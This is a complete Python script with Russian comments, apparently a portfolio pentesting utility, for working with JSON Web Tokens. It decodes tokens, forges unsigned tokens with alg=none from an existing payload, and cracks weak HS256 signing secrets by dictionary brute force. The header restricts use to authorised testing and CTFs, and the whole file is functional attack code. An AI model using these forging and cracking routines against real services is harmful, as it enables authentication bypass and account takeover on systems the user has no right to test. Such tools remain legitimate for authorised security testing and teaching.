#!/usr/bin/env python3
"""
jwt_inspect.py — учебная утилита для анализа и тестирования JWT.

Возможности:
  decode  — разобрать токен (header / payload) без проверки подписи
  none    — собрать токен с alg=none (тест на принятие неподписанных токенов)
  brute   — подобрать HMAC-секрет HS256 по словарю (слабый ключ)

⚠️  Только для авторизованного тестирования (свои стенды, CTF, bug bounty
    в рамках scope). Использование против чужих систем без разрешения незаконно.

Автор: портфолио k1ra_0. Зависимости: только стандартная библиотека.
"""
import argparse
import base64
import hashlib
import hmac
import json
import sys


def b64url_decode(data: str) -> bytes:
    pad = "=" * (-len(data) % 4)
    return base64.urlsafe_b64decode(data + pad)


def b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def decode(token: str) -> None:
    try:
        header_b64, payload_b64, _sig = token.split(".")
    except ValueError:
        sys.exit("[-] Не похоже на JWT (ожидается header.payload.signature)")
    header = json.loads(b64url_decode(header_b64))
    payload = json.loads(b64url_decode(payload_b64))
    print("[header] ", json.dumps(header, indent=2, ensure_ascii=False))
    print("[payload]", json.dumps(payload, indent=2, ensure_ascii=False))


def forge_none(token: str) -> None:
    """Собрать токен с alg=none и той же нагрузкой (подпись пустая)."""
    header_b64, payload_b64, _ = token.split(".")
    header = {"alg": "none", "typ": "JWT"}
    new_header = b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    print(f"{new_header}.{payload_b64}.")


def brute(token: str, wordlist: str) -> None:
    header_b64, payload_b64, sig_b64 = token.split(".")
    signing_input = f"{header_b64}.{payload_b64}".encode()
    target = b64url_decode(sig_b64)
    with open(wordlist, "r", encoding="utf-8", errors="ignore") as fh:
        for line in fh:
            secret = line.rstrip("\n")
            calc = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
            if hmac.compare_digest(calc, target):
                print(f"[+] Найден секрет: {secret!r}")
                return
    print("[-] Секрет не найден в словаре")


def main() -> None:
    p = argparse.ArgumentParser(description="JWT inspect / tamper (educational)")
    sub = p.add_subparsers(dest="cmd", required=True)
    d = sub.add_parser("decode", help="разобрать токен")
    d.add_argument("token")
    n = sub.add_parser("none", help="собрать токен с alg=none")
    n.add_argument("token")
    b = sub.add_parser("brute", help="подобрать HS256-секрет по словарю")
    b.add_argument("token")
    b.add_argument("wordlist")
    args = p.parse_args()

    if args.cmd == "decode":
        decode(args.token)
    elif args.cmd == "none":
        forge_none(args.token)
    elif args.cmd == "brute":
        brute(args.token, args.wordlist)


if __name__ == "__main__":
    main()
